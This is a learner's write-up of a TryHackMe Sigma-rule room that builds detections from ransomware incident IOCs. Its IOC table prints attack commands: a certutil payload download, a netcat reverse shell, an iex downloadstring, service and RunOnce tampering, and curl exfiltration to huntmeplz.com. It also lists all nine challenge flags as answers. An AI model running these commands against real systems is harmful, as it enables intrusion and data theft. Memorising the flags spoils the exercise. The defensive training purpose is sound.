# L2-7.4. SigHunt

This room aims to be a supplementary room for Sigma rule creation. In this scenario, you will act as one of the Detection Engineers that will craft Sigma Rules based on the Indicators of Compromise (IOCs) collected by your Incident Responders.

- **Run** - Submit your Sigma rule and see if it detects the malicious IOC.
- **Text Editor**  Write your Sigma rule in this section.
- **Create Rule** - Create a Sigma rule for the malicious IOC.
- **View Log** - View the log details associated with the malicious IOC.

![Sighunt Interface.](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/4dbbf6e373e444b39500af6c68d98fbb.png)

### Huntme Incident

**Scenario:** You are hired as a Detection Engineer for your organization. During your first week, a ransomware incident has just concluded, and the Incident Responders of your organization have successfully mitigated the threat. With their collective effort, the Incident Response (IR) Team provided the IOCs based on their investigation. Your task is to create Sigma rules to improve the detection capabilities of your organization and prevent future incidents similar to this.

**Indicators of Compromise**

Based on the given incident report, the Incident Responders discovered the following attack chain:

- Execution of malicious HTA payload from a phishing link. (HTA: HTML Application (HTA) files are files that contain HTML, JScript, and or VBScript code that can be executed on client system. This can to lead to more dynamic applications or remote code execution on a client or victim.)
- Execution of Certutil tool to download Netcat binary.
- Netcat execution to establish a reverse shell.
- Enumeration of privilege escalation vectors through PowerUp.ps1.
- Abused service modification privileges to achieve System privileges.
- Collected sensitive data by archiving via 7-zip.
- Exfiltrated sensitive data through **cURL** binary.
- Executed ransomware with **huntme** as the file extension.

In addition, the Incident Responders provided a table of IOCs at your disposal.

| Attack Technique | Indicators of Compromise |
| --- | --- |
| HTA payload | Parent Image: chrome.exe
Image: mshta.exe
Command Line: C:\Windows\SysWOW64\mshta.exe C:\Users\victim\Downloads\update.hta |
| Certutil Download | Image: certutil.exe
Command Line: certutil -urlcache -split -f http://huntmeplz.com/ransom.exe ransom.exe |
| Netcat Reverse Shell | Image: nc.exe
Command Line: C:\Users\victim\AppData\Local\Temp\nc.exe huntmeplz.com 4444 -e cmd.exe
MD5 Hash: 523613A7B9DFA398CBD5EBD2DD0F4F38 |
| PowerUp Enumeration | Image: powershell.exe
Command Line: powershell "iex(new-object net.webclient).downloadstring('http://huntmeplz.com/PowerUp.ps1'); Invoke-AllChecks;" |
| Service Binary Modification | Image: sc.exe
Command Line: sc.exe config SNMPTRAP binPath= "C:\Users\victim\AppData\Local\Temp\rev.exe huntmeplz.com 4443 -e cmd.exe" |
| RunOnce Persistence | Image: reg.exe
Command Line: reg add "HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v MicrosoftUpdate /t REG_SZ /d "C:\Windows\System32\cmdd.exe" |
| 7-zip Collection | Image: 7z.exe
Command Line: 7z a exfil.zip * -p |
| cURL Exfiltration | Image: curl.exe
Command Line: curl -d @exfil.zip http://huntmeplz.com:8080/ |
| Ransomware File Encryption | Image: ransom.exe
Target Filename: *.huntme |

**Rule Creation Standards**

The Detection Engineering Team follows a standard when creating a Sigma Rule. You may refer to the guidelines below.

| Attack Technique | Required Detection Fields |
| --- | --- |
| HTA payload | • EventID
• ParentImage
• Image |
| Certutil Download | • EventID
• Image
• CommandLine |
| Netcat Reverse Shell | • EventID
• Image
• CommandLine
• Hashes |
| PowerUp Enumeration | • EventID
• Image
• CommandLine |
| Service Binary Modification | • EventID
• Image
• CommandLine |
| RunOnce Persistence | • EventID
• Image
• CommandLine |
| 7-zip Collection | • EventID
• Image
• CommandLine |
| cURL Exfiltration | • EventID
• Image
• CommandLine |
| Ransomware File Encryption | • EventID
• TargetFilename |
|  |  |

**Answer the questions below**

- Filled in the log details according to the IoC tables provided at the beginning of the room when the scenario was explained.
- Found the answers to the rule creation standards on the website by clicking **View Log**, which provided the web address.

> What is the Challenge #1 flag? THM{ph1sh1ng_msht4_101}
> 

![image.png](L2-7%204%20SigHunt/image.png)

> Wshat is the Challenge #2 flag? THM{n0t_just_4_c3rts}
> 

![image.png](L2-7%204%20SigHunt/image%201.png)

> What is the Challenge #3 flag? THM{cl4ss1c_n3tc4t_r3vs}
> 

![image.png](L2-7%204%20SigHunt/image%202.png)

> What is the Challenge #4 flag? THM{p0wp0wp0w3rup_3num}
> 

![image.png](L2-7%204%20SigHunt/image%203.png)

> What is the Challenge #5 flag? THM{ov3rpr1v1l3g3d_s3rv1c3}
> 

![image.png](L2-7%204%20SigHunt/image%204.png)

> What is the Challenge #6 flag? THM{h1d3_m3_1n_run0nc3}
> 

![image.png](L2-7%204%20SigHunt/image%205.png)

> What is the Challenge #7 flag? THM{c0ll3ct1ng_7z_ftw}
> 

![image.png](L2-7%204%20SigHunt/image%206.png)

> What is the Challenge #8 flag? THM{cUrling_0n_w1nd0ws}
> 

![image.png](L2-7%204%20SigHunt/image%207.png)

> What is the Challenge #9 flag? THM{huntm3_pl34s3}
> 

![image.png](L2-7%204%20SigHunt/image%208.png)